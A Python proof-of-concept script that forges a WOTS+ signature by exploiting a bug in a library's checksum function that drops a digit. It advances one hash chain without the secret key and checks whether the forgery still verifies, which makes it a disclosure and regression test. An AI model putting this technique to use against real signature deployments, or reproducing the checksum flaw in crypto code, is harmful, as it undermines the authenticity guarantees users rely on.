#!/usr/bin/env python3
"""PoC: WOTS+ forgery from a dropped checksum digit.

Run against the unfixed `wots_checksum` and this forges a signature for a
message the key never signed. With the FIPS 205 left-shift restored it
reports that the forgery fails.

    python poc_wots_checksum_forgery.py
"""

import struct

from sphincs_minus import (
    WOTS_HASH,
    base_w,
    make_adrs,
    wots_chain,
    wots_checksum,
    wots_pk_from_sig,
    wots_sign,
    wotsParams,
)

N, W = 16, 16
wp = wotsParams(N, W)
L1, L2, LOG_W = wp["l1"], wp["l2"], wp["logW"]


def main() -> int:
    max_csum = L1 * (W - 1)
    print(f"n={N} w={W} l1={L1} l2={L2}")
    print(f"checksum range 0..{max_csum}, carried in {L2} base-{W} digits "
          f"({L2 * LOG_W} bits) inside {(L2 * LOG_W + 7) // 8} bytes")

    # How many distinct checksums survive the trip through the digits?
    reached = {}
    for c in range(max_csum + 1):
        digits = [W - 1] * L1
        remaining = c
        for i in range(L1):
            take = min(remaining, W - 1)
            digits[i] = (W - 1) - take
            remaining -= take
        reached.setdefault(tuple(wots_checksum(digits, W, L2)), []).append(c)
    print(f"distinct checksum values : {max_csum + 1}")
    print(f"distinct digit vectors   : {len(reached)}")

    # A message with room to raise digit 0, and a checksum whose lowest digit
    # is nonzero so that paying for the raise stays invisible.
    msg = bytes([0x09, 0x3a, 0xc8, 0xd5, 0xde, 0xd2, 0xb9, 0x07,
                 0x16, 0xd1, 0xa3, 0x1f, 0x3b, 0xe9, 0xe8, 0xbe])
    digits = base_w(msg, W, L1)
    idx = next(i for i, d in enumerate(digits) if d < W - 1)

    forged = bytearray(msg)
    byte_i = idx // 2
    if idx % 2 == 0:
        forged[byte_i] = (forged[byte_i] & 0x0F) | ((digits[idx] + 1) << 4)
    else:
        forged[byte_i] = (forged[byte_i] & 0xF0) | (digits[idx] + 1)
    forged = bytes(forged)
    fdigits = base_w(forged, W, L1)

    print(f"\nmessage {msg.hex()}  digit[{idx}]={digits[idx]}  "
          f"checksum={sum((W - 1) - d for d in digits)}")
    print(f"forged  {forged.hex()}  digit[{idx}]={fdigits[idx]}  "
          f"checksum={sum((W - 1) - d for d in fdigits)}")
    print(f"checksum digits, message: {wots_checksum(digits, W, L2)}")
    print(f"checksum digits, forged : {wots_checksum(fdigits, W, L2)}")

    pk_seed, sk_seed = b"\x01" * N, b"\x02" * N
    adrs = make_adrs(layer=0, tree=0, typ=WOTS_HASH, kp_addr=0)

    sig = wots_sign(N, W, pk_seed, sk_seed, adrs, msg)
    pk = wots_pk_from_sig(N, W, pk_seed, adrs, sig, msg)

    # Walk the one chain forward. The secret key is never touched.
    chain_adrs = bytearray(adrs)
    chain_adrs[20:24] = struct.pack(">I", idx)
    chain_adrs[16:20] = struct.pack(">I", WOTS_HASH)
    forged_sig = list(sig)
    forged_sig[idx] = wots_chain(N, pk_seed, bytes(chain_adrs), sig[idx],
                                 digits[idx], 1)
    forged_pk = wots_pk_from_sig(N, W, pk_seed, adrs, forged_sig, forged)

    print(f"\npk from honest signature: {pk.hex()}")
    print(f"pk from forged signature: {forged_pk.hex()}")
    if pk == forged_pk:
        print("\nFORGED: the forged signature verifies under the same public key.")
        return 1
    print("\nOK: the forged signature does not verify.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
